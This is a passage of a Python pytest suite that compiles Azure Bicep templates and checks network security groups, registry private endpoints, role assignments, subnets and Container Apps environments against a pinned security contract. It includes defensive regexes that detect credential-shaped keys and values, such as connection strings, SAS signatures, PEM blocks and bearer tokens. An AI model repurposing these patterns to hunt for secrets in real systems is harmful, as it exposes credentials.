                ("registryEndpointIp", "registryDataEndpointIp")),
    "sandbox": ("sandboxName", "[format('acrfapsandbox{0}', variables('suffix'))]", EXPECTED_SANDBOX_REGISTRY_PROPERTIES,
                ("sandboxRegistryEndpointIp", "sandboxRegistryDataEndpointIp")),
}
# The registries' names at deploy time start with these (the what-if tells them apart by name).
REGISTRY_NAME_PREFIXES = {"gateway": "acrfapagentpoc", "sandbox": "acrfapsandbox"}


def _pe_ip_configs(ip_var: str, data_ip_var: str) -> list[dict]:
    """A private endpoint's members: login server and the regional data endpoint, each on its IP."""
    return [
        {"name": "registry", "properties": {"groupId": "registry", "memberName": "registry",
                                            "privateIPAddress": f"[parameters('{ip_var}')]"}},
        {"name": "registry-data", "properties": {"groupId": "registry",
                                                 "memberName": "[format('registry_data_{0}', variables('location'))]",
                                                 "privateIPAddress": f"[parameters('{data_ip_var}')]"}},
    ]


# The private DNS zone that resolves both registries' login servers and data endpoints to their
# private endpoints. Only zones and their VNet links may carry the 'global' location (no
# region, no data); A records carry no location at all.
PRIVATE_DNS_ZONE = "privatelink.azurecr.io"
GLOBAL_LOCATION_TYPES = frozenset({"Microsoft.Network/privateDnsZones",
                                   "Microsoft.Network/privateDnsZones/virtualNetworkLinks"})

SECRET_NAME = re.compile(r"key|secret|password|connection|token|credential", re.I)
# Credential-shaped names, matched against every key anywhere in the compiled tree (resource
# properties, parameter/variable/output names). No current key matches. No exception for ACA's
# `passwordSecretRef`: it names a registry password, and the registry has no password (admin
# user off), so WI#13 must pull with the managed identity instead.
CREDENTIAL_KEY = re.compile(
    r"key|secret|passw|pwd|token|credential|certificate|connectionstring|sas|customerid|"
    r"instrumentation|thumbprint|signature", re.I)
# Credential-shaped literal values (connection strings, PEM blocks), under any key.
# Credential-shaped literal values under any key: connection strings (Application Insights,
# storage, Service Bus/Event Hubs, SQL), SAS tokens and URLs, Functions keys in a URL, PEM blocks,
# bearer tokens and JWTs. No value in today's tree matches.
CREDENTIAL_VALUE = re.compile(
    r"InstrumentationKey=|AccountKey=|SharedAccessKey|SharedAccessSignature=|AccessKey=|Password=|Pwd=|"
    r"client_secret=|[?&]sig=|[?&]code=|-----BEGIN|Bearer\s+[\w.~+/-]{16,}|eyJ[\w-]{10,}\.[\w-]{10,}", re.I)


# --------------------------------------------------------------------------- helpers


def _const(name: str) -> str:
    m = re.search(rf"^var {name} = '([^']*)'$", CONSTANTS.read_text(), re.M)
    assert m, f"{name} not declared in {CONSTANTS}"
    return m.group(1)


def _strip_comments(src: str) -> str:
    """Drop // and /* */ comments; Bicep strings are single-quoted."""
    src = re.sub(r"/\*.*?\*/", "", src, flags=re.S)
    out = []
    for line in src.splitlines():
        in_str = False
        for i, ch in enumerate(line):
            if ch == "'":
                in_str = not in_str
            elif not in_str and line.startswith("//", i):
                line = line[:i]
                break
        out.append(line)
    return "\n".join(out)


def _bicep_cmd() -> list[str]:
    for candidate in (shutil.which("bicep"), str(Path.home() / ".azure" / "bin" / "bicep")):
        if candidate and os.access(candidate, os.X_OK):
            return [candidate, "build"]
    if shutil.which("az"):
        return ["az", "bicep", "build", "--file"]
    pytest.fail("no Bicep CLI found: install `bicep` or `az bicep install`")


# Only the .NET extraction dir of the standalone bicep binary lives here; compiled templates
# are never written to disk (`--stdout`), so there is nothing to read back.
_BUILD_DIR = Path(tempfile.mkdtemp(prefix="fap-bicep-"))


def _bicep_env() -> dict[str, str]:
    env = dict(os.environ)
    # The standalone bicep binary is a .NET single-file bundle; give it a writable
    # extraction dir so it also runs where $HOME is read-only.
    env.setdefault("DOTNET_BUNDLE_EXTRACT_BASE_DIR", str(_BUILD_DIR / "dotnet"))
    return env


def _bicep_version() -> str:
    cmd = _bicep_cmd()
    argv = ["az", "bicep", "version"] if cmd[0] == "az" else [cmd[0], "--version"]
    proc = subprocess.run(argv, capture_output=True, text=True, env=_bicep_env(), timeout=300)
    m = re.search(r"Bicep CLI version (\d+\.\d+\.\d+)", proc.stdout + proc.stderr)
    assert m, f"cannot read the Bicep CLI version: {proc.stdout}{proc.stderr}"
    return m.group(1)


def _compile(template: Path) -> tuple[str, str]:
    """Compile one template to stdout; return (ARM JSON text, diagnostics text)."""
    proc = subprocess.run([*_bicep_cmd(), str(template), "--stdout"],
                          capture_output=True, text=True, env=_bicep_env(), timeout=300)
    diagnostics = "\n".join(line for line in proc.stderr.splitlines()
                            if line.strip() and "new Bicep release" not in line)
    if proc.returncode != 0:
        pytest.fail(f"bicep build failed for {template}:\n{diagnostics}")
    return proc.stdout, diagnostics


def _no_duplicate_json_keys(pairs: list[tuple[str, object]]) -> dict:
    """AB#36: json.loads keeps the last of two equal keys; a reader that keeps the first would
    see another template. Refuse the shape instead, as poc/sandbox/images.py does for duplicate
    keys (it does not refuse the NaN/Infinity constants; _load_compiled_json does)."""
    out: dict = {}
    for key, value in pairs:
        assert key not in out, f"compiled template is not plain JSON: duplicate key {key!r}"
        out[key] = value
    return out


def _no_json_constant(name: str):
    raise AssertionError(f"compiled template is not plain JSON: {name}")


def _load_compiled_json(text: str) -> dict:
    """The compiled template text, parsed without last-wins on a duplicate key and without the
    NaN/Infinity extensions (each an AssertionError)."""
    return json.loads(text, object_pairs_hook=_no_duplicate_json_keys, parse_constant=_no_json_constant)


@cache
def _build(main: Path) -> tuple[dict, str]:
    """Compile a main.bicep; return (its whole compiled tree, diagnostics text).

    The only way a test gets a compiled template. It refuses anything that is not a
    subscription-scope main.bicep, so a module file can never be compiled and asserted on
    in isolation: properties are judged on the tree main.bicep deploys."""
    if main.name != "main.bicep":
        raise ValueError(f"_build compiles main.bicep trees only, not {main}")
    text, diagnostics = _compile(main)
    tpl = _load_compiled_json(text)
    if "subscriptionDeploymentTemplate" not in tpl.get("$schema", ""):
        raise ValueError(f"{main} is not a subscription-scope main template: {tpl.get('$schema')}")
    return tpl, diagnostics


def _diagnostics(template: Path) -> str:
    """Compile-only: the diagnostics of one template. The compiled template is discarded."""
    return _compile(template)[1]


_LOCAL_REF = re.compile(r"\bmodule\s+\w+\s+'([^']+)'|\bimport\b[^']*?\bfrom\s+'([^']+)'", re.S)


def _source_closure(main: Path) -> list[Path]:
    """main.bicep plus every Bicep file it reaches through `module` and `import`, wherever it
    lives (a module outside infra/ is included). Only local references are allowed."""
    seen: list[Path] = []
    todo = [main.resolve()]
    while todo:
        path = todo.pop()
        if path in seen:
            continue
        seen.append(path)
        for m in _LOCAL_REF.finditer(_strip_comments(path.read_text())):
            ref = m.group(1) or m.group(2)
            assert not re.match(r"^(br|ts)[:/]", ref), f"{path.name}: non-local module reference {ref!r}"
            todo.append((path.parent / ref).resolve())
    return seen


def _resources(template: dict) -> list[dict]:
    res = template.get("resources", [])
    return list(res.values()) if isinstance(res, dict) else list(res)


def _nested(resource: dict) -> dict | None:
    """The inline template of a deployment (module) resource, else None.

    Every deployment must carry its template inline: a ``templateLink`` (or a missing
    template) would deploy content these tests never see. AB#36 fix round 3 (S13): likewise a
    ``parametersLink``, whose values ARM binds while the contract reads the passed ``parameters``
    (or the defaults). Both keys are matched after case-folding, as ARM matches property names."""
    if resource.get("type", "").lower() != "microsoft.resources/deployments":
        return None
    props = resource.get("properties", {})
    for key in props:
        assert str(key).casefold() not in ("templatelink", "parameterslink"), (
            f"deployment {resource.get('name')} uses {key}: its content is not in the compiled tree")
    assert isinstance(props.get("template"), dict), (
        f"deployment {resource.get('name')} has no inline template")
    return props["template"]


def _walk_templates(template: dict):
    """Yield the template and every nested module template."""
    yield template
    for r in _resources(template):
        nested = _nested(r)
        if nested is not None:
            yield from _walk_templates(nested)


def _tree(template: dict, deployment: dict | None = None):
    """Yield (resource, its template, the deployment resource holding that template) for every
    resource declaration in the template and all nested module templates."""
    for r in _resources(template):
        yield r, template, deployment
        nested = _nested(r)
        if nested is not None:
            yield from _tree(nested, r)


def _one(template: dict, rtype: str) -> dict:
    matches = [r for r in _resources(template) if r.get("type") == rtype and not r.get("existing")]
    assert len(matches) == 1, f"expected exactly one {rtype}, got {len(matches)}"
    return matches[0]


def _tree_one(main: dict, rtype: str) -> tuple[dict, dict, dict | None]:
    matches = [t for t in _tree(main) if t[0].get("type") == rtype and not t[0].get("existing")]
    assert len(matches) == 1, f"expected exactly one {rtype} in the tree, got {len(matches)}"
    return matches[0]


def _tree_all(main: dict, rtype: str) -> list[tuple[dict, dict, dict | None]]:
    """Every declaration (not `existing` reference) of `rtype` in the tree."""
    return [t for t in _tree(main) if t[0].get("type") == rtype and not t[0].get("existing")]


def _check_sandbox_destinations(rules: list[dict]) -> None:
    """No Allow rule of the sandbox NSG names a SANDBOX_FORBIDDEN_DESTINATIONS entry (or a regional form)."""
    for rule in rules:
        p = rule["properties"]
        if p.get("access") != "Allow":
            continue
        dest = str(p.get("destinationAddressPrefix"))
        for forbidden in SANDBOX_FORBIDDEN_DESTINATIONS:
            assert dest != forbidden and not dest.startswith(forbidden + "."), (
                f"sandbox NSG allows a forbidden destination: {rule['name']} -> {dest}")


def _check_nsg(nsg: str, rules: list[dict], subst: dict[str, str]) -> None:
    """One NSG's contract (EXPECTED_NSG_RULES[nsg]), applied to compiled rules (expressions)
    or resolved ones; `subst` maps the placeholders to the values the rules must carry."""
    by_dir: dict[str, dict[str, tuple]] = {"Inbound": {}, "Outbound": {}}
    for rule in rules:
        p = rule["properties"]
        # Azure rejects NSG rule descriptions longer than 140 characters.
        assert len(p.get("description") or "") <= 140, f"{nsg} {rule['name']}: description over 140 chars"
        for key, value in p.items():
            assert key in RULE_TOLERATED_KEYS or not value, f"{nsg} {rule['name']}: sets {key}={value!r}"
        assert rule["name"] not in by_dir[p["direction"]], f"{nsg}: duplicate rule {rule['name']}"
        by_dir[p["direction"]][rule["name"]] = tuple(p.get(f) for f in RULE_FIELDS)
    if nsg == SANDBOX_NSG:
        _check_sandbox_destinations(rules)

    for direction in ("Outbound", "Inbound"):
        expected = EXPECTED_NSG_RULES[nsg][direction]
        want = {name: tuple(subst.get(v, v) for v in spec) for name, spec in expected.items()}
        got = by_dir[direction]
        assert set(got) == set(want), f"{nsg} {direction} rules drifted: {sorted(got)}"
        for name in want:
            assert got[name] == want[name], f"{nsg} {direction} {name}: {got[name]} != {want[name]}"


# --------------------------------------------------------------------------- tree contract
# Each check takes the compiled main.bicep (the whole nested tree) and raises
# AssertionError on violation. test_tree_contract_rejects_mutation (compiled scratch copies)
# and test_tree_contract_rejects_synthetic_mutation (edits of the compiled tree) prove each bites.


def _expr(value: str) -> str:
    """An ARM template value as it appears inside an expression: `[x]` -> x, literal -> 'literal'."""
    return value[1:-1] if value.startswith("[") and value.endswith("]") else f"'{value}'"


def _module_output(main: dict, passed: str) -> tuple[dict, str]:
    """(the deployment resource, output name) that a `[reference('<module>').outputs.<o>.value]`
    parameter value is wired from, or AssertionError if it is not such a reference."""
    m = re.fullmatch(r"\[reference\('(\w+)'\)\.outputs\.(\w+)\.value\]", passed)
    assert m and isinstance(main.get("resources"), dict) and m.group(1) in main["resources"], (
        f"not wired from a module output: {passed}")
    return main["resources"][m.group(1)], m.group(2)


def _check_deployments_inline(main: dict) -> None:
    """Every module deployment carries its template inline (enforced while walking), evaluates
    its expressions in its own (inner) scope, and deploys incrementally (Complete mode would
    delete whatever else is in the resource group)."""
    for r, _, _ in _tree(main):
        if _nested(r) is None:
            continue
        p = r["properties"]
        assert p.get("expressionEvaluationOptions") == {"scope": "inner"}, (
            f"deployment {r.get('name')} does not evaluate in the inner scope: {p.get('expressionEvaluationOptions')}")
        assert p.get("mode") == "Incremental", f"deployment {r.get('name')} mode drifted: {p.get('mode')}"


def _check_no_child_security_rules(main: dict) -> None:
    """NSG rules exist only inline in the one NSG, where _check_network pins them exactly."""
    for r, _, _ in _tree(main):
        rtype = r.get("type", "").lower()
        assert not rtype.endswith("/securityrules"), f"child security rule resource: {r.get('name')}"
        assert not rtype.endswith("/subnets"), f"child subnet resource: {r.get('name')}"


def _check_resource_inventory(main: dict) -> None:
    """The set of resource types, the count of each, their apiVersions and top-level keys
    equal the allowlist."""
    declared: dict[str, int] = {}
    existing: dict[str, int] = {}
    loops: set[tuple[str, bool]] = set()
    for r, _, _ in _tree(main):
        bucket = existing if r.get("existing") else declared
        bucket[r["type"]] = bucket.get(r["type"], 0) + 1
        if "copy" in r:
            loops.add((r["type"], bool(r.get("existing"))))
    assert set(declared) == set(EXPECTED_TREE_DECLARATIONS), (
        f"resource types drifted: unexpected {sorted(set(declared) - set(EXPECTED_TREE_DECLARATIONS))}, "
        f"missing {sorted(set(EXPECTED_TREE_DECLARATIONS) - set(declared))}")
    assert declared == EXPECTED_TREE_DECLARATIONS, f"resource counts drifted: {declared}"
    assert existing == EXPECTED_TREE_EXISTING, f"existing references drifted: {existing}"
    assert loops == EXPECTED_COPY_LOOPS, f"copy loops drifted: {sorted(loops)}"
    for r, _, deployment in _tree(main):
        extra = sorted(set(r) - RESOURCE_KEYS - TYPE_RESOURCE_KEYS.get(r["type"], set()))
        assert not extra, f"resource keys drifted: {r.get('name')} sets {extra}"
        assert "resourceGroup" not in r or (deployment is None and _nested(r) is not None), (
            f"resource keys drifted: {r.get('name')} targets resource group {r['resourceGroup']}")
        assert "scope" not in r or r["type"] in (
            "Microsoft.Authorization/roleAssignments", "Microsoft.Insights/diagnosticSettings"), (
            f"resource keys drifted: {r.get('name')} sets a scope")
        assert r.get("apiVersion") == EXPECTED_API_VERSIONS.get(r["type"]), (
            f"apiVersion drifted: {r['type']}@{r.get('apiVersion')}")


def _check_role_assignments(main: dict) -> None:
    """Every role assignment in the tree is declared with the registries and is one of: AcrPull,
    scoped to the gateway registry (never the anonymous-pull sandbox registry), for exactly the two
    pull identities (one copy loop); or (WI#27) AcrPush, one assignment on each of the two
    registries, for exactly the push identity. Every identity is looked up in the PoC resource
    group. Nothing else holds a push-capable role, anywhere."""
    assignments = [t for t in _tree(main) if "roleassignments" in t[0].get("type", "").lower()]
    assert len(assignments) == 3, f"expected 3 role assignment declarations, got {len(assignments)}"
    registries = _registries(main)
    _, tpl, deployment = registries["gateway"]
    for ra, ra_tpl, ra_dep in assignments:
        assert ra["type"] == "Microsoft.Authorization/roleAssignments" and not ra.get("existing"), ra["type"]
        assert ra_dep is not None, "role assignment declared at subscription scope"
        assert ra_tpl is tpl, "role assignment is not declared with the registries"
        assert set(ra["properties"]) == {"principalId", "principalType", "roleDefinitionId"}, sorted(ra["properties"])
        assert ra["properties"]["principalType"] == "ServicePrincipal"
    assert tpl["variables"]["acrPullRoleId"] == ACR_PULL_ROLE_ID
    assert tpl["variables"]["acrPushRoleId"] == ACR_PUSH_ROLE_ID
    role_expr = "[subscriptionResourceId('Microsoft.Authorization/roleDefinitions', variables('{}'))]"
    pulls = [ra for ra, _, _ in assignments if ra["properties"]["roleDefinitionId"] == role_expr.format("acrPullRoleId")]
    pushes = [ra for ra, _, _ in assignments if ra["properties"]["roleDefinitionId"] == role_expr.format("acrPushRoleId")]
    other = [ra["properties"]["roleDefinitionId"] for ra, _, _ in assignments if ra not in pulls and ra not in pushes]
    assert not other, f"role is not AcrPull or AcrPush: {other}"
    assert len(pulls) == 1, f"expected one AcrPull declaration (a copy loop), got {len(pulls)}"
    (ra,) = pulls
    p = ra["properties"]

    # AcrPull scope: the gateway registry, nothing wider or other.
    assert ra.get("scope") == "[format('Microsoft.ContainerRegistry/registries/{0}', parameters('name'))]", (
        f"role assignment not scoped to the registry: {ra.get('scope')}")

    # AcrPull principals: one assignment per entry of pullIdentityNames, each the principal of
    # the user-assigned identity of that name in this resource group (the lookup carries no
    # scope, resourceGroup or subscriptionId that would point it at a same-named identity elsewhere).
    assert ra.get("copy", {}).get("count") == "[length(parameters('pullIdentityNames'))]", ra.get("copy")
    loop_name = ra["copy"]["name"]
    lookups = [r for r in _resources(tpl) if r.get("existing")]
    assert len(lookups) == 2, f"expected two identity lookups (pull loop, push), got {len(lookups)}"
    loop = [r for r in lookups if "copy" in r]
    assert len(loop) == 1, f"identity lookup drifted: {[sorted(r) for r in lookups]}"
    (ident,) = loop
    assert set(ident) == {"copy", "existing", "type", "apiVersion", "name"}, f"identity lookup drifted: {sorted(ident)}"
    assert ident["type"] == "Microsoft.ManagedIdentity/userAssignedIdentities"
    assert ident["name"] == "[parameters('pullIdentityNames')[copyIndex()]]"
    assert ident["copy"]["count"] == "[length(parameters('pullIdentityNames'))]"
    assert p["principalId"] == (
        f"[reference(format('{ident['copy']['name']}[{{0}}]', copyIndex())).principalId]"
    ), f"principal is not the looked-up pull identity: {p['principalId']} ({loop_name})"

    # Resolve pullIdentityNames as main passes it: exactly the two pull identities.
    passed = deployment["properties"]["parameters"]["pullIdentityNames"]["value"]
    resolved = [_resolve_main_var(main, v) for v in passed]
    assert len(resolved) == len(set(resolved)) == 2, f"AcrPull granted to {resolved}"
    assert set(resolved) == PULL_IDENTITY_NAMES, resolved

    # AcrPush (WI#27): exactly one on each registry, for the push identity alone.
    (push_ident,) = [r for r in lookups if "copy" not in r]
    assert push_ident == {"existing": True, "type": "Microsoft.ManagedIdentity/userAssignedIdentities",
                          "apiVersion": "2023-01-31", "name": "[parameters('pushIdentityName')]"}, (
        f"identity lookup drifted: {push_ident}")
    symbols = {id(r): k for k, r in tpl["resources"].items()} if isinstance(tpl["resources"], dict) else {}
    push_symbol = symbols.get(id(push_ident))
    scopes = []
    for push in pushes:
        assert "copy" not in push, f"AcrPush is a copy loop: {push.get('copy')}"
        assert push["properties"]["principalId"] == f"[reference('{push_symbol}').principalId]", (
            f"AcrPush principal is not the push identity lookup: {push['properties']['principalId']}")
        scopes.append(push.get("scope"))
    want_scopes = sorted(f"[format('Microsoft.ContainerRegistry/registries/{{0}}', parameters('{REGISTRIES[role][0]}'))]"
                         for role in REGISTRIES)
    assert sorted(map(str, scopes)) == want_scopes, f"AcrPush is not on exactly the two registries: {scopes}"
    push_name = _resolve_main_var(main, deployment["properties"]["parameters"].get("pushIdentityName", {}).get("value", ""))
    assert push_name == PUSH_IDENTITY_NAME, f"AcrPush granted to {push_name!r}, not the push identity"
    assert _created_identity_names(main) == IDENTITY_NAMES, f"identities drifted: {_created_identity_names(main)}"


def _resolve_main_var(main: dict, expr: str) -> str:
    m = re.fullmatch(r"\[variables\('(\w+)'\)\]", expr)
    value = main["variables"][m.group(1)] if m else expr
    assert isinstance(value, str) and not value.startswith("["), f"unresolvable identity name {expr!r}"
    return value


def _created_identity_names(main: dict) -> set[str]:
    names = set()
    for r, tpl, deployment in _tree(main):
        if r["type"] == "Microsoft.ManagedIdentity/userAssignedIdentities" and not r.get("existing"):
            m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", r["name"])
            assert m and deployment is not None, r["name"]
            names.add(_resolve_main_var(main, deployment["properties"]["parameters"][m.group(1)]["value"]))
    return names


def _passed_literal(deployment: dict, value: str) -> str:
    """A module template value resolved to the literal main passes for it: `[parameters('p')]`
    -> the value main gives `p` (which must be a literal); a literal stays as it is."""
    m = re.fullmatch(r"\[parameters\('(\w+)'\)\]", value)
    if not m:
        return value
    passed = deployment["properties"]["parameters"].get(m.group(1), {}).get("value")
    assert isinstance(passed, str) and not passed.startswith("["), f"not a literal from main: {value} = {passed!r}"
    return passed


def _subnets_by_name(main: dict) -> tuple[dict, dict, dict, dict[str, dict]]:
    """(VNet, its template, the network deployment, {resolved subnet name: subnet})."""
    vnet, vnet_tpl, network = _tree_one(main, "Microsoft.Network/virtualNetworks")
    subnets = vnet["properties"]["subnets"]
    by_name = {_passed_literal(network, s["name"]): s for s in subnets}
    assert len(by_name) == len(subnets), f"duplicate subnet names: {[s['name'] for s in subnets]}"
    return vnet, vnet_tpl, network, by_name


def _check_subnet_wiring(main: dict, passed: str, subnet_name: str, what: str) -> None:
    """`passed` (a module parameter value in main) is the network module's output for the
    subnet NAMED `subnet_name`, not a literal id, another module's output or another subnet."""
    vnet, vnet_tpl, network, by_name = _subnets_by_name(main)
    try:
        source, output = _module_output(main, passed)
    except AssertionError:
        raise AssertionError(f"{what} subnet is not wired from the network module: {passed}") from None
    assert source is network, f"{what} subnet is not wired from the network module: {passed}"
    assert subnet_name in by_name, f"{what} subnet {subnet_name} is not in the VNet: {sorted(by_name)}"
    want = (f"[resourceId('Microsoft.Network/virtualNetworks/subnets', {_expr(vnet['name'])}, "
            f"{_expr(by_name[subnet_name]['name'])})]")
    got = vnet_tpl.get("outputs", {}).get(output, {}).get("value")
    assert got == want, f"{what} subnet output is not the pinned subnet: {output} = {got}"


def _check_endpoint_ips(main: dict, deployment: dict, what: str) -> None:
    """Main's four endpoint-IP variables are exactly the pinned derivations from the
    private-endpoint prefix, and `deployment` receives them unchanged (no literal, no other
    expression), so the NSG rules and the endpoints' ipConfigurations use the same addresses."""
    got = {k: main.get("variables", {}).get(k) for k in EXPECTED_ENDPOINT_IP_VARS}
    assert got == EXPECTED_ENDPOINT_IP_VARS, f"registry endpoint IPs drifted: {got}"
    for name in EXPECTED_ENDPOINT_IP_VARS:
        passed = deployment["properties"]["parameters"].get(name, {}).get("value")
        assert passed == f"[variables('{name}')]", f"{what} {name} is not main's endpoint IP: {passed}"


def _nsgs_by_name(main: dict) -> dict[str, tuple[dict, dict, dict | None]]:
    """{resolved NSG name: (NSG, its template, its deployment)} for every NSG in the tree."""
    nsgs = {}
    for nsg, tpl, deployment in _tree_all(main, "Microsoft.Network/networkSecurityGroups"):
        name = _passed_literal(deployment, nsg["name"]) if deployment else nsg["name"]
        assert name not in nsgs, f"duplicate NSG name: {name}"
        nsgs[name] = (nsg, tpl, deployment)
    return nsgs


# The compiled expressions each NSG placeholder stands for inside the network module.
COMPILED_NSG_SUBST = {
    "<infra>": "[parameters('infraSubnetPrefix')]", "<sandbox>": "[parameters('sandboxSubnetPrefix')]",
    "<build>": "[parameters('buildSubnetPrefix')]",
    "<gateway>": "[parameters('gatewayDestinationPrefix')]",
    "<registry-ip>": "[parameters('registryEndpointIp')]", "<data-ip>": "[parameters('registryDataEndpointIp')]",
    "<sandbox-registry-ip>": "[parameters('sandboxRegistryEndpointIp')]",
    "<sandbox-data-ip>": "[parameters('sandboxRegistryDataEndpointIp')]",
}


def _check_network(main: dict) -> None:
    """One VNet with exactly five subnets (the delegated gateway subnet, the private-endpoint
    subnet, the delegated sandbox subnet, and since WI#16 Azure Firewall's two subnets), the
    first three each bound to its OWN NSG and the ACA subnets to their own route table (pinned by
    _check_routes), and each NSG's exact rule set, with the values the rule expressions depend on:
    main's subnet prefixes, its four endpoint IPs and its gateway destination (the static IP /32
    once set). The firewall subnets carry nothing but their prefix (no NSG, no route table)."""
    nsgs = _nsgs_by_name(main)
    assert set(nsgs) == set(EXPECTED_NSG_RULES), f"NSGs drifted: {sorted(nsgs)}"
    templates = {id(tpl) for _, tpl, _ in nsgs.values()}
    assert len(templates) == 1, "the NSGs must be declared together"
    network = next(iter(nsgs.values()))[2]
    for name, (nsg, _, _) in nsgs.items():
        assert set(nsg["properties"]) == {"securityRules"}, f"{name} properties drifted: {sorted(nsg['properties'])}"
        _check_nsg(name, nsg["properties"]["securityRules"], COMPILED_NSG_SUBST)
    _check_endpoint_ips(main, network, "network")
    # The gateway destination: main's one derivation from gatewayStaticIp (a /32 of it, else the
    # gateway subnet), passed unchanged, so both NSGs' gateway rules use the same value.
    got = main.get("variables", {}).get("gatewayDestinationPrefix")
    assert got == EXPECTED_GATEWAY_DESTINATION_VAR, f"gateway destination drifted: {got}"
    passed = network["properties"]["parameters"].get("gatewayDestinationPrefix", {}).get("value")
    assert passed == "[variables('gatewayDestinationPrefix')]", f"network gateway destination is not main's: {passed}"

    vnet, vnet_tpl, _, by_name = _subnets_by_name(main)
    assert id(vnet_tpl) in templates, "VNet and NSGs must be declared together"
    assert set(vnet["properties"]) == VNET_KEYS, f"VNet properties drifted: {sorted(vnet['properties'])}"
    assert vnet["properties"]["addressSpace"] == {"addressPrefixes": ["[parameters('vnetAddressPrefix')]"]}, (
        f"VNet address space drifted: {vnet['properties']['addressSpace']}")
    # Exactly these subnets, in this order (names resolved from what main passes).
    assert list(by_name) == EXPECTED_SUBNET_NAMES, f"subnets drifted: {list(by_name)}"
    nsg_ref = {name: {"id": f"[resourceId('Microsoft.Network/networkSecurityGroups', {_expr(nsg['name'])})]"}
               for name, (nsg, _, _) in nsgs.items()}

    # The two ACA subnets: pinned keys (no NAT gateway, service endpoints or private-endpoint
    # policy), their own prefix, NSG and route table, delegated to Microsoft.App/environments.
    tables = {name: rt for name, (rt, _, _) in _route_tables_by_name(main).items()}
    for subnet in (ACA_SUBNET_NAME, SANDBOX_SUBNET_NAME):
        sp = by_name[subnet]["properties"]
        assert set(sp) == SUBNET_KEYS, f"subnet properties drifted: {subnet}: {sorted(sp)}"
        assert sp["addressPrefix"] == f"[parameters('{SUBNET_PREFIX_PARAMS[subnet]}')]", (
            f"subnet {subnet} prefix drifted: {sp['addressPrefix']}")
        assert sp["networkSecurityGroup"] == nsg_ref[SUBNET_NSGS[subnet]], (
            f"subnet {subnet} NSG drifted: {sp['networkSecurityGroup']}")
        delegated = [d["properties"]["serviceName"] for d in sp["delegations"]]
        assert delegated == ["Microsoft.App/environments"], f"subnet {subnet} delegation drifted: {delegated}"
        rt = tables.get(SUBNET_ROUTE_TABLES[subnet])
        want_rt = {"id": f"[resourceId('Microsoft.Network/routeTables', {_expr(rt['name'])})]"} if rt else None
        assert want_rt and sp["routeTable"] == want_rt, f"subnet {subnet} route table drifted: {sp['routeTable']}"

    # The push host's subnet (WI#27): its own prefix, NSG and route table, no delegation, and (fix
    # round 1, S-L3) no default outbound access, so the VM never gets Azure's implicit public
    # outbound address; nothing else.
    sp = by_name[BUILD_SUBNET_NAME]["properties"]
    rt = tables.get(SUBNET_ROUTE_TABLES[BUILD_SUBNET_NAME])
    want = {"addressPrefix": f"[parameters('{SUBNET_PREFIX_PARAMS[BUILD_SUBNET_NAME]}')]", "defaultOutboundAccess": False,
            "networkSecurityGroup": nsg_ref[BUILD_NSG],
            "routeTable": {"id": f"[resourceId('Microsoft.Network/routeTables', {_expr(rt['name'])})]"} if rt else None}
    assert sp == want, f"subnet {BUILD_SUBNET_NAME} drifted: {sp}"

    # Azure Firewall's subnets: exactly their prefix (no NSG, no route table, no delegation).
    for subnet in FIREWALL_SUBNETS:
        sp = by_name[subnet]["properties"]
        assert sp == {"addressPrefix": f"[parameters('{SUBNET_PREFIX_PARAMS[subnet]}')]"}, (
            f"firewall subnet {subnet} drifted: {sp}")

    # The private-endpoint subnet: no delegation, its own NSG, and NSG enforcement on the
    # private endpoints in it (privateEndpointNetworkPolicies 'Enabled'), nothing else.
    pe = by_name[PE_SUBNET_NAME]["properties"]
    assert pe == {"addressPrefix": "[parameters('privateEndpointSubnetPrefix')]", "networkSecurityGroup": nsg_ref[PE_NSG],
                  "privateEndpointNetworkPolicies": "Enabled"}, f"private-endpoint subnet drifted: {pe}"

    # The prefixes the rules and the subnets are written against come from main's parameters,
    # whose defaults are pinned (the what-if checks the resolved values).
    passed = {k: v.get("value") for k, v in network["properties"]["parameters"].items()}
    for name in NETWORK_PREFIX_PARAMS:
        assert passed.get(name) == f"[parameters('{name}')]", f"network {name} is not main's parameter: {passed.get(name)}"
    defaults = {k: v.get("defaultValue") for k, v in main.get("parameters", {}).items()}
    assert defaults == EXPECTED_MAIN_PARAMS, f"main parameters drifted: {defaults}"


ENV_PROPERTY_KEYS = {"vnetConfiguration", "infrastructureResourceGroup", "workloadProfiles", "zoneRedundant",
                     "appLogsConfiguration", "peerAuthentication"}


def _environments(main: dict) -> dict[str, tuple[dict, dict, dict]]:
    """{resolved environment name: (environment, its template, its deployment)}: exactly ENVIRONMENTS."""
    envs = {}
    for env, tpl, deployment in _tree_all(main, "Microsoft.App/managedEnvironments"):
        assert deployment is not None, f"environment declared at subscription scope: {env['name']}"
        name = _passed_literal(deployment, env["name"])
        assert name not in envs, f"duplicate environment name: {name}"
        envs[name] = (env, tpl, deployment)
    assert set(envs) == set(ENVIRONMENTS), f"environments drifted: {sorted(envs)}"
    return envs


def _check_environment(main: dict) -> None:
    """Both environments: internal, VNet-injected into exactly their pinned subnet (the gateway
    environment into snet-aca-infra, the sandbox environment into snet-aca-sandbox), mTLS on,
    no zone redundancy, Consumption only, logs via azure-monitor (no shared key), their own
    platform resource group, and no other property."""
    for name, (env, _, deployment) in _environments(main).items():
        subnet, infra_rg_expr, _ = ENVIRONMENTS[name]
        p = env["properties"]
        assert p["vnetConfiguration"]["internal"] is True, f"environment is not internal: {name}"
        assert p["peerAuthentication"]["mtls"]["enabled"] is True, f"mTLS between apps is off: {name}"
        assert set(p) == ENV_PROPERTY_KEYS, f"environment properties drifted: {name}: {sorted(p)}"
        assert set(p["vnetConfiguration"]) == {"infrastructureSubnetId", "internal"}, (
            f"environment vnetConfiguration drifted: {name}: {sorted(p['vnetConfiguration'])}")
        assert p["peerAuthentication"] == {"mtls": {"enabled": True}}, (
            f"environment peerAuthentication drifted: {name}: {p['peerAuthentication']}")
        assert p.get("zoneRedundant") is False, f"environment zone redundancy drifted: {p.get('zoneRedundant')!r}"
        profiles = [w.get("workloadProfileType") for w in p.get("workloadProfiles", [])]
        assert profiles == ["Consumption"], f"workload profiles drifted: {profiles}"
        assert p["workloadProfiles"] == [{"name": "Consumption", "workloadProfileType": "Consumption"}], (
            f"workload profiles drifted: {p['workloadProfiles']}")
        # azure-monitor + the diagnostic setting: the workspace shared key is never needed.
        assert p.get("appLogsConfiguration") == {"destination": "azure-monitor"}, (
            f"app logs configuration drifted: {p.get('appLogsConfiguration')}")

        # Subnet wiring: the environment's subnet is the network module's output for its pinned
        # subnet, selected by name (not by position), not any other subnet id.
        assert p["vnetConfiguration"]["infrastructureSubnetId"] == "[parameters('infraSubnetId')]"
